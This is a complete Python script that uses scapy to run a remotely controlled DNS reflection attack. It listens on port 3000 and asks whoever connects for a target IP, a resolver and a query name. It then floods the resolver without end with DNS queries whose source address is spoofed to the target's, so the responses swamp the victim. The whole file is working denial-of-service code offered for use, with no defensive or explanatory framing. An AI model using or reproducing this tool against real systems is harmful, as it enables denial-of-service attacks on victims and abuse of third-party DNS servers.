import socket
from scapy.all import *

def start_server(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind((host, port))
    s.listen(1)
    while True:
        soc, _ = s.accept()
        soc.send("Connection established.\n".encode())

        soc.send("Write target IP:\n".encode())
        target_IP = soc.recv(1024)
        if not isIPv4(target_IP):
            soc.send("Invalid IP, closing connection.\n".encode())
            soc.shutdown(socket.SHUT_RDWR)
            soc.close()
            continue

        soc.send("Write DNS server/resolver IP to use:\n".encode())
        resolver_IP = soc.recv(1024)
        if not isIPv4(resolver_IP):
            soc.send("Invalid IP, closing connection.\n".encode())
            soc.shutdown(socket.SHUT_RDWR)
            soc.close()
            continue

        soc.send("Write query name to use:\n".encode())
        query = soc.recv(1024)


        execute_attack(target_IP, resolver_IP, query)



def execute_attack(target_IP, resolver, query):
        while True:
            packet = IP(src=target_IP.decode(), dst=resolver.decode()) / \
                     UDP(dport=(53)) / \
                     DNS(qd=DNSQR(qname=query.decode()))

            send(packet, verbose=True)


def isIPv4(ip: bytes) -> bool:
    try:
        socket.inet_aton(ip.decode().strip())
        return True
    except (UnicodeDecodeError, socket.error):
        return False


def main():
    start_server("0.0.0.0", 3000)

main()


